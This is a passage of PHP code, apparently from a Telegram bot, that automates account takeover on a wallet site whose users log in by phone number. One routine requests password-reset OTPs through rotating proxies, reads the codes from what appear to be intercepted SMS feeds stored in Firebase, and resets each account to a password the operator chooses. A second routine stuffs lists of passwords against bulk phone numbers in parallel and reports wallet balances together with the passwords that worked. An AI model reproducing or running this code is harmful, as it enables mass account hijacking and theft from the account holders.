            if (($d['phone'] ?? '') === $clean) {
                $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
                $matchedDev = ['cid' => $cleanCid, 'base_url' => $d['base_url']];
                break;
            }
        }
        if ($matchedDev) {
            $list[] = [
                'cid' => $matchedDev['cid'],
                'phone' => $clean,
                'base_url' => $matchedDev['base_url'],
                'proxy' => pickUnusedProxy($usedProxies, $devIdx),
                'new_pass' => $customPass,
                'status' => 'pending',
                'error' => '',
                'otp' => '',
                'baseline' => [],
            ];
            $devIdx++;
        } else {
            $list[] = [
                'cid' => '',
                'phone' => $clean,
                'base_url' => '',
                'proxy' => null,
                'new_pass' => $customPass,
                'status' => 'failed',
                'error' => 'FIREBASE ME NUMBER NAHI MILA',
                'otp' => '',
                'baseline' => [],
            ];
        }
    }

    $total = count($list);
    $done = 0;
    $success = 0;
    $failed = 0;
    foreach ($list as $item) {
        if ($item['status'] === 'failed') {
            $done++;
            $failed++;
        }
    }

    $totalPages = count(computePages($total));
    $term = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'site' => $siteKey,
        'url' => implode(',', array_slice($working_urls, 0, 50)),
        'total' => $total,
        'current_page' => 0,
        'done' => $done,
        'success' => $success,
        'failed' => $failed,
        'devices' => $list,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] !== 'pending' || empty($dev['base_url']) || empty($dev['cid'])) continue;
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    if (!empty($baselineUrls)) {
        $baselineRaw = multiGetJson($baselineUrls, 5);
        foreach ($baselineRaw as $i => $msgs) {
            if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
        }
        setTerminalState($uid, $term);
    }

    $pending_otp = [];
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'pending') {
            $term['devices'][$i]['status'] = 'sending_otp';
            $pending_otp[$i] = 1;
        }
    }
    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    for ($try = 1; $try <= 5; $try++) {
        if (empty($pending_otp)) break;
        $still_pending = [];
        foreach (array_chunk($pending_otp, BATCH_SIZE, true) as $chunk) {
            $mh = curl_multi_init(); $hs = [];
            foreach ($chunk as $i => $attempt) {
                $hs[$i] = buildForgotOtpHandle($term['devices'][$i]['phone'], $term['devices'][$i]['proxy'] ?? null, $siteKey);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $cErr = curl_error($ch);
                curl_multi_remove_handle($mh, $ch); curl_close($ch);
                $j = json_decode((string)$r, true);
                $attempt = $chunk[$i];

                $otpSentOk = ($code >= 200 && $code < 300) && (
                    !empty($j['success'])
                    || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1', 'sent']))
                    || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'otp') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                );

                if ($otpSentOk) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                } else {
                    if ($cErr !== '' || $code === 0 || $code === 407) {
                        $term['devices'][$i]['proxy'] = pickUnusedProxy($usedProxies, $i + $try);
                    }
                    if ($try < 5) $still_pending[$i] = $attempt + 1;
                    else {
                        $term['devices'][$i]['status'] = 'failed';
                        $apiErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $cErr !== '' ? 'OTP NET ERR' : ($apiErr !== '' ? substr($apiErr, 0, 24) : ('OTP FAIL ' . $code));
                        $term['failed']++; $term['done']++;
                    }
                }
            }
            curl_multi_close($mh);
        }
        $pending_otp = $still_pending;
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    $waitStart = time();
    while ((time() - $waitStart) < OTP_WAIT_SECONDS) {
        $term = getTerminalState($uid);
        if (!empty($term['cancelled'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'waiting_otp') {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        $newly_found = [];
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (is_array($msgs)) {
                    foreach ($msgs as $mid => $msg) {
                        if (!is_array($msg)) continue;
                        $body = extractMessageText($msg);
                        if ($body === '') continue;
                        if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                        $otp = extractOtp($body);
                        if ($otp) {
                            $term['devices'][$i]['baseline'][] = (string)$mid;
                            $term['devices'][$i]['otp'] = $otp;
                            $term['devices'][$i]['status'] = 'registering';
                            $newly_found[$i] = $otp;
                            break;
                        }
                    }
                }
            }
        }

        if (!empty($newly_found)) {
            foreach (array_chunk($newly_found, BATCH_SIZE, true) as $chunk) {
                $mh = curl_multi_init(); $hs = [];
                foreach ($chunk as $i => $otp) {
                    $hs[$i] = buildResetForgotPasswordHandle(
                        $term['devices'][$i]['phone'],
                        $otp,
                        $term['devices'][$i]['new_pass'],
                        $term['devices'][$i]['proxy'] ?? null,
                        $siteKey
                    );
                    curl_multi_add_handle($mh, $hs[$i]);
                }

                $active = null;
                do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

                foreach ($hs as $i => $ch) {
                    $r = curl_multi_getcontent($ch);
                    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_multi_remove_handle($mh, $ch); curl_close($ch);
                    $j = json_decode((string)$r, true);

                    $resetOk = ($code >= 200 && $code < 300) && (
                        !empty($j['success'])
                        || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1']))
                        || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'reset') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                        || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'password') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                    );

                    if ($resetOk) {
                        $term['devices'][$i]['status'] = 'completed';
                        $term['success']++;
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $rErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $rErr !== '' ? substr($rErr, 0, 24) : ('RESET FAIL ' . $code);
                        $term['failed']++;
                    }
                    $term['done']++;
                }
                curl_multi_close($mh);
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (' . OTP_WAIT_SECONDS . 'S)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $resultParts = [
        ['🔓', null], [" FORGET PASSWORD RESULT\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL: $total | ", null],
        ['✅', null], [" RESET: " . ($term['success'] ?? 0) . " | ", null],
        ['❌', null], [" FAILED: " . ($term['failed'] ?? 0) . "\n\n", null],
    ];
    foreach ($term['devices'] as $d) {
        $resultParts[] = ['⭐', null];
        $resultParts[] = [" " . $d['phone'] . " ", null];
        if ($d['status'] === 'completed') {
            $resultParts[] = ['✅', null];
            $resultParts[] = [" ", null];
            $resultParts[] = [$d['new_pass'], null, 'code'];
            $resultParts[] = ["\n", null];
        } else {
            $resultParts[] = ['❌', null];
            $resultParts[] = [" " . ($d['error'] ?? 'FAILED') . "\n", null];
        }
    }
    send_premium($chat_id, $resultParts, mainMenuKeyboard($uid));
}

/* ================= ADMIN BULK LOGIN & BALANCE CHECK (8 CONCURRENT) ================= */

function extractPhonesFromBulkText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', $text, $m)) {
        foreach ($m[1] as $raw) {
            $p = cleanPhone($raw);
            if ($p) $found[] = $p;
        }
    }
    return $found;
}

function extractPasswordsFromBulkText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $out = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $p = trim($line);
        if ($p !== '') $out[] = $p;
    }
    return $out;
}

function findTokenRecursive($data) {
    if (is_string($data)) {
        $s = trim($data);
        if (preg_match('/^[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+$/', $s)) return $s;
        if (strlen($s) >= 20 && !preg_match('/\s/', $s)) return $s;
        return null;
    }
    if (!is_array($data)) return null;
    foreach (['token', 'accessToken', 'access_token', 'jwt', 'authToken', 'auth_token', 'bearer'] as $k) {
        if (!empty($data[$k]) && is_string($data[$k])) return trim($data[$k]);
    }
    foreach (['data', 'result', 'user', 'auth'] as $nk) {
        if (!empty($data[$nk]) && is_array($data[$nk])) {
            $t = findTokenRecursive($data[$nk]);
            if ($t) return $t;
        }
    }
    foreach ($data as $v) {
        if (is_array($v)) {
            $t = findTokenRecursive($v);
            if ($t) return $t;
        }
    }
    return null;
}

function parseBalanceNumber($val) {
    if ($val === null || is_bool($val) || is_array($val) || is_object($val)) {
        return null;
    }
    $str = trim((string)$val);
    if ($str === '') return null;
    $clean = preg_replace('/[^0-9.\-]/', '', $str);
    if ($clean === '' || !is_numeric($clean)) return null;
    return (float)$clean;
}

function findBalanceRecursive($data, $depth = 0) {
    if ($depth > 6 || !is_array($data)) return null;
    $priorityKeys = [
        'balance', 'wallet', 'walletBalance', 'wallet_balance',
        'availableBalance', 'available_balance', 'mainBalance', 'main_balance',
        'totalBalance', 'total_balance', 'currentBalance', 'current_balance',
        'chips', 'pts', 'point', 'points'
    ];
    foreach ($priorityKeys as $k) {
        if (array_key_exists($k, $data)) {
            $num = parseBalanceNumber($data[$k]);
            if ($num !== null) {
                return ['key' => $k, 'amount' => $num, 'raw' => (string)$data[$k]];
            }
        }
    }
    foreach (['data', 'result', 'walletData', 'user', 'profile', 'account'] as $nk) {
        if (isset($data[$nk]) && is_array($data[$nk])) {
            $res = findBalanceRecursive($data[$nk], $depth + 1);
            if ($res !== null) return $res;
        }
    }
    foreach ($data as $k => $v) {
        if (is_array($v)) {
            $res = findBalanceRecursive($v, $depth + 1);
            if ($res !== null) return $res;
        }
    }
    return null;
}

function httpPostJsonRequest($url, $payload, $bearerToken = null, $proxy = null, $timeout = 12, $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($payload),
        CURLOPT_HTTPHEADER => browserHeaders(true, $bearerToken, $cfg['key']),
        CURLOPT_TIMEOUT => $timeout,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);
    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    return [
        'code' => $code,
        'err' => $err,
        'raw' => $raw === false ? '' : (string)$raw,
        'json' => is_array($json) ? $json : null,
    ];
}

function httpGetJsonRequest($url, $bearerToken = null, $proxy = null, $timeout = 12, $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPGET => true,
        CURLOPT_HTTPHEADER => browserHeaders(true, $bearerToken, $cfg['key']),
        CURLOPT_TIMEOUT => $timeout,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);
    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    return [
        'code' => $code,
        'err' => $err,
        'raw' => $raw === false ? '' : (string)$raw,
        'json' => is_array($json) ? $json : null,
    ];
}

function batchPostJsonRequests($items, $timeout = 12, $site = null) {
    $cfg = getSiteCfg($site);
    if (empty($items)) return [];
    $mh = curl_multi_init();
    $handles = [];

    foreach ($items as $k => $it) {
        $ch = curl_init($it['url']);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($it['payload'] ?? []),
            CURLOPT_HTTPHEADER => browserHeaders(true, $it['token'] ?? null, $cfg['key']),
            CURLOPT_TIMEOUT => $timeout,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($ch, $it['proxy'] ?? null);
        curl_multi_add_handle($mh, $ch);
        $handles[$k] = $ch;
    }

    $active = null;
    do {
        $mrc = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.1);
    } while ($active && $mrc == CURLM_OK);

    $out = [];
    foreach ($handles as $k => $ch) {
        $raw = curl_multi_getcontent($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $err = curl_error($ch);
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);
        $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
        $out[$k] = [
            'code' => $code,
            'err' => $err,
            'raw' => $raw === false ? '' : (string)$raw,
            'json' => is_array($json) ? $json : null,
        ];
    }
    curl_multi_close($mh);
    return $out;
}

function batchGetJsonRequests($items, $timeout = 12, $site = null) {
    $cfg = getSiteCfg($site);
    if (empty($items)) return [];
    $mh = curl_multi_init();
    $handles = [];

    foreach ($items as $k => $it) {
        $ch = curl_init($it['url']);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_HTTPGET => true,
            CURLOPT_HTTPHEADER => browserHeaders(true, $it['token'] ?? null, $cfg['key']),
            CURLOPT_TIMEOUT => $timeout,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($ch, $it['proxy'] ?? null);
        curl_multi_add_handle($mh, $ch);
        $handles[$k] = $ch;
    }

    $active = null;
    do {
        $mrc = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.1);
    } while ($active && $mrc == CURLM_OK);

    $out = [];
    foreach ($handles as $k => $ch) {
        $raw = curl_multi_getcontent($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $err = curl_error($ch);
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);
        $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
        $out[$k] = [
            'code' => $code,
            'err' => $err,
            'raw' => $raw === false ? '' : (string)$raw,
            'json' => is_array($json) ? $json : null,
        ];
    }
    curl_multi_close($mh);
    return $out;
}

function evaluateBalanceFromResponses($loginRes, $infoRes, $cfgRes = null) {
    if ($loginRes['err'] !== '') {
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'LOGIN NET ERROR'];
    }
    if ($loginRes['code'] < 200 || $loginRes['code'] >= 300) {
        $msg = is_array($loginRes['json']) ? trim((string)($loginRes['json']['message'] ?? $loginRes['json']['msg'] ?? $loginRes['json']['error'] ?? '')) : '';
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => $msg !== '' ? ('LOGIN NAHI HUA - ' . substr($msg, 0, 28)) : ('LOGIN NAHI HUA (' . $loginRes['code'] . ')')];
    }
    if (is_array($loginRes['json']) && isset($loginRes['json']['success']) && $loginRes['json']['success'] === false) {
        $msg = trim((string)($loginRes['json']['message'] ?? $loginRes['json']['msg'] ?? ''));
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => $msg !== '' ? ('LOGIN NAHI HUA - ' . substr($msg, 0, 28)) : 'LOGIN NAHI HUA'];
    }

    $token = is_array($loginRes['json']) ? findTokenRecursive($loginRes['json']) : null;
    $loginBal = is_array($loginRes['json']) ? findBalanceRecursive($loginRes['json']) : null;
    $infoBal = ($infoRes && is_array($infoRes['json'])) ? findBalanceRecursive($infoRes['json']) : null;

    $balFound = null;
    if ($infoBal !== null && ($loginBal === null || $infoBal['amount'] > 0 || $loginBal['amount'] <= 0)) {
        $balFound = $infoBal;
    } elseif ($loginBal !== null) {
        $balFound = $loginBal;
    } elseif ($cfgRes && is_array($cfgRes['json'])) {
        $balFound = findBalanceRecursive($cfgRes['json']);
    }

    if ($balFound !== null) {
        $amt = (float)$balFound['amount'];
        $disp = rtrim(rtrim(number_format($amt, 2, '.', ''), '0'), '.');
        if ($disp === '') $disp = '0';
        return [
            'ok' => true,
            'amount' => $amt,
            'balance' => $disp,
            'issue' => '',
        ];
    }

    if (!is_array($loginRes['json']) && trim($loginRes['raw']) === '') {
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'LOGIN RESPONSE KHALI AAYA'];
    }
    if (is_array($loginRes['json']) && !$token) {
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'LOGIN NAHI HUA'];
    }
    if ($infoRes && $infoRes['err'] !== '') {
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'BALANCE SERVER ERROR'];
    }
    if ($infoRes && !is_array($infoRes['json']) && trim($infoRes['raw']) === '') {
        return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'BALANCE RESPONSE KHALI AAYA'];
    }
    return ['ok' => false, 'amount' => 0.0, 'balance' => '0', 'issue' => 'BALANCE NAHI MILA'];
}

function checkSingleAccountBalance($phone, $password, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $loginRes = httpPostJsonRequest($cfg['user_login'], [
        'userid' => (string)$phone,
        'type' => 'phone',
        'password' => (string)$password,
        'countrycode' => '91',
    ], null, $proxy, 12, $cfg['key']);

    if ($loginRes['err'] !== '' || $loginRes['code'] < 200 || $loginRes['code'] >= 300 || (is_array($loginRes['json']) && isset($loginRes['json']['success']) && $loginRes['json']['success'] === false)) {
        return evaluateBalanceFromResponses($loginRes, null, null);
    }

    $token = is_array($loginRes['json']) ? findTokenRecursive($loginRes['json']) : null;
    $infoRes = httpPostJsonRequest($cfg['user_info'], [], $token, $proxy, 12, $cfg['key']);
    $cfgRes = null;
    if (findBalanceRecursive($loginRes['json'] ?? []) === null && findBalanceRecursive($infoRes['json'] ?? []) === null && $infoRes['code'] >= 200 && $infoRes['code'] < 300 && trim($infoRes['raw']) === '') {
        $cfgRes = httpGetJsonRequest($cfg['client_config'], $token, $proxy, 12, $cfg['key']);
    }
    return evaluateBalanceFromResponses($loginRes, $infoRes, $cfgRes);
}

function handleAdminBalanceStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_bal_phones']);
    send_premium($chat_id, [
        ['💰', null], [" ADMIN CHECK BALANCE\n\n", null],
        ["BULK PHONE NUMBERS BHEJEIN (TEXT ME YA .TXT FILE ME):", null],
    ], cancelKeyboard());
}

function handleAdminBalancePhonesInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT PHONE NUMBERS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_bal_passes',
        'bal_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " NUMBERS\n\n", null],
        ['🔑', null], [" AB BULK PASSWORDS BHEJEIN (5-10 PASSWORDS EK SAATH TEXT YA .TXT ME — 8 NUMBERS EK SAATH CHECK HONGE):", null],
    ], cancelKeyboard());
}

function runAdminBulkBalanceCheck($uid, $chat_id, $phones, $passwords, $site = null) {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    $cfg = getSiteCfg($siteKey);
    clearState($uid);
    $savedPass = getUserPasswords($uid)['account_password'];

    $passPool = [];
    foreach ($passwords as $p) {
        $p = trim((string)$p);
        if ($p !== '' && !in_array($p, $passPool, true)) {
            $passPool[] = $p;
        }
    }
    if ($savedPass !== '' && !in_array($savedPass, $passPool, true)) {
        $passPool[] = $savedPass;
    }

    $cleanPhones = [];
    foreach ($phones as $ph) {
        $cp = cleanPhone($ph) ?: trim((string)$ph);
        if ($cp !== '') $cleanPhones[] = $cp;
    }

    $total = count($cleanPhones);
    $passCount = count($passPool);
    $concurrency = max(1, (int)BALANCE_CHECK_CONCURRENCY);
    $usedProxies = [];

    $statusMsg = send_premium($chat_id, [
        ['💰', null], [" CHECKING BALANCE FOR $total ACCOUNTS ({$concurrency} PARALLEL)...\n", null],
        ['🔑', null], [" PASSWORD LIST: $passCount PASSWORDS (AUTO-TRY)\n\n", null],
        ['⏳', null], [" PROGRESS: 0/$total", null],
    ]);
    $statusMid = $statusMsg['result']['message_id'] ?? null;

    $resultsByIdx = [];
    $doneNow = 0;
    $okCount = 0;
    $issueCount = 0;
    $lastEdit = 0.0;

    if (empty($passPool)) {
        foreach ($cleanPhones as $idx => $cp) {
            $resultsByIdx[$idx] = [
                'phone' => $cp,
                'ok' => false,
                'amount' => 0.0,
                'label' => 'PASSWORD NAHI MILA',
            ];
            $issueCount++;
            $doneNow++;
        }
    } else {
        // Prepare ordered password queues per phone
        $phoneQueues = [];
        foreach ($cleanPhones as $idx => $cp) {
            $ordered = $passPool;
            if (isset($passwords[$idx]) && trim((string)$passwords[$idx]) !== '') {
                $firstPass = trim((string)$passwords[$idx]);
                $ordered = array_values(array_unique(array_merge([$firstPass], $passPool)));
            }
            $phoneQueues[$idx] = [
                'phone' => $cp,
                'proxy' => pickUnusedProxy($usedProxies, $idx),
                'queue' => $ordered,
                'last_issue' => 'LOGIN NAHI HUA',
                'tried_count' => 0,
            ];
        }

        // Process up to $concurrency (8) numbers simultaneously
        $activeSlots = [];
        $nextPhoneIdx = 0;

        while ($nextPhoneIdx < $total || !empty($activeSlots)) {
            while (count($activeSlots) < $concurrency && $nextPhoneIdx < $total) {
                $pIdx = $nextPhoneIdx++;
                $qData = $phoneQueues[$pIdx];
                if (empty($qData['queue'])) {
                    $resultsByIdx[$pIdx] = [
                        'phone' => $qData['phone'],
                        'ok' => false,
                        'amount' => 0.0,
                        'label' => $qData['last_issue'] . ' [' . $qData['tried_count'] . ' PASS TRIED]',
                    ];
                    $issueCount++;
                    $doneNow++;
                    continue;
                }
                $tryPass = array_shift($phoneQueues[$pIdx]['queue']);
                $phoneQueues[$pIdx]['tried_count']++;
                $activeSlots[$pIdx] = [
                    'phone' => $qData['phone'],
                    'pass' => $tryPass,
                    'proxy' => $qData['proxy'],
                ];
            }

            if (empty($activeSlots)) break;

            $loginBatch = [];
            foreach ($activeSlots as $pIdx => $slot) {
                $loginBatch[$pIdx] = [
                    'url' => $cfg['user_login'],
                    'payload' => [
                        'userid' => (string)$slot['phone'],
                        'type' => 'phone',
                        'password' => (string)$slot['pass'],
                        'countrycode' => '91',
                    ],
                    'token' => null,
                    'proxy' => $slot['proxy'],
                ];
            }
            $loginResBatch = batchPostJsonRequests($loginBatch, 12, $siteKey);

            $needInfoBatch = [];
            $loggedInMap = [];
            foreach ($activeSlots as $pIdx => $slot) {
                $lRes = $loginResBatch[$pIdx] ?? ['code' => 0, 'err' => 'LOGIN NET ERROR', 'raw' => '', 'json' => null];
                $loggedInMap[$pIdx] = $lRes;
                $canFetchInfo = ($lRes['err'] === '' && $lRes['code'] >= 200 && $lRes['code'] < 300 && !(is_array($lRes['json']) && isset($lRes['json']['success']) && $lRes['json']['success'] === false));
                if ($canFetchInfo) {
                    $tok = is_array($lRes['json']) ? findTokenRecursive($lRes['json']) : null;
                    $needInfoBatch[$pIdx] = [
                        'url' => $cfg['user_info'],
                        'payload' => [],
                        'token' => $tok,
                        'proxy' => $slot['proxy'],
                    ];
                }
            }

            $infoResBatch = !empty($needInfoBatch) ? batchPostJsonRequests($needInfoBatch, 12, $siteKey) : [];

            $needCfgBatch = [];
            foreach ($needInfoBatch as $pIdx => $iReq) {
                $lRes = $loggedInMap[$pIdx];
                $iRes = $infoResBatch[$pIdx] ?? null;
                if ($iRes && findBalanceRecursive($lRes['json'] ?? []) === null && findBalanceRecursive($iRes['json'] ?? []) === null && $iRes['code'] >= 200 && $iRes['code'] < 300 && trim($iRes['raw']) === '') {
                    $needCfgBatch[$pIdx] = [
                        'url' => $cfg['client_config'],
                        'payload' => [],
                        'token' => $iReq['token'],
                        'proxy' => $iReq['proxy'],
                    ];
                }
            }
            $cfgResBatch = !empty($needCfgBatch) ? batchGetJsonRequests($needCfgBatch, 12, $siteKey) : [];

            foreach ($activeSlots as $pIdx => $slot) {
                $lRes = $loggedInMap[$pIdx];
                $iRes = $infoResBatch[$pIdx] ?? null;
                $cRes = $cfgResBatch[$pIdx] ?? null;
                $eval = evaluateBalanceFromResponses($lRes, $iRes, $cRes);

                if (!empty($eval['ok'])) {
                    $resultsByIdx[$pIdx] = [
                        'phone' => $slot['phone'],
                        'ok' => true,
                        'amount' => (float)$eval['amount'],
                        'label' => '₹' . $eval['balance'] . ' (' . $slot['pass'] . ')',
                    ];
                    $okCount++;
                    $doneNow++;
                    unset($activeSlots[$pIdx]);
                } else {
                    $phoneQueues[$pIdx]['last_issue'] = $eval['issue'] ?: 'LOGIN NAHI HUA';
                    if (!empty($phoneQueues[$pIdx]['queue'])) {
                        $nextPass = array_shift($phoneQueues[$pIdx]['queue']);
                        $phoneQueues[$pIdx]['tried_count']++;
                        $activeSlots[$pIdx]['pass'] = $nextPass;
                    } else {
                        $resultsByIdx[$pIdx] = [
                            'phone' => $slot['phone'],
                            'ok' => false,
                            'amount' => 0.0,
                            'label' => $phoneQueues[$pIdx]['last_issue'] . ' [' . $phoneQueues[$pIdx]['tried_count'] . ' PASS TRIED]',
                        ];
                        $issueCount++;
                        $doneNow++;
                        unset($activeSlots[$pIdx]);
                    }
                }
            }

            $now = microtime(true);
            if ($statusMid && (($now - $lastEdit) >= 1.5 || $doneNow === $total)) {
                $lastEdit = $now;
                edit_premium($chat_id, $statusMid, [
                    ['💰', null], [" CHECKING BALANCE FOR $total ACCOUNTS ({$concurrency} PARALLEL)...\n\n", null],
                    ['📊', null], [" PROGRESS: $doneNow/$total | OK: $okCount | ISSUES: $issueCount", null],
                ]);
            }
        }
    }

    if ($statusMid) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $statusMid]);
    }

    $rows = [];
    $withBalanceNumbers = [];
    $noBalanceNumbers = [];
    $notCheckedNumbers = [];

    for ($idx = 0; $idx < $total; $idx++) {
        $item = $resultsByIdx[$idx] ?? [
            'phone' => $cleanPhones[$idx] ?? '',
            'ok' => false,
            'amount' => 0.0,
            'label' => 'BALANCE CHECK NAHI HUA',
        ];
        $cp = $item['phone'];
        $rows[] = $item;

        if (!empty($item['ok'])) {
            if ((float)($item['amount'] ?? 0.0) > 0.0) {
                if (!in_array($cp, $withBalanceNumbers, true)) $withBalanceNumbers[] = $cp;
            } else {
                if (!in_array($cp, $noBalanceNumbers, true)) $noBalanceNumbers[] = $cp;
            }
        } else {
            if (!in_array($cp, $notCheckedNumbers, true)) $notCheckedNumbers[] = $cp;
        }
    }

    $chunks = array_chunk($rows, PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['💰', null], [" BALANCE CHECK (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" OK: $okCount | ", null],
            ['❌', null], [" ISSUES: $issueCount\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['ok']) {
                $parts[] = ['✅', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            }
        }
        $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
        $parts[] = ['🏁', null];
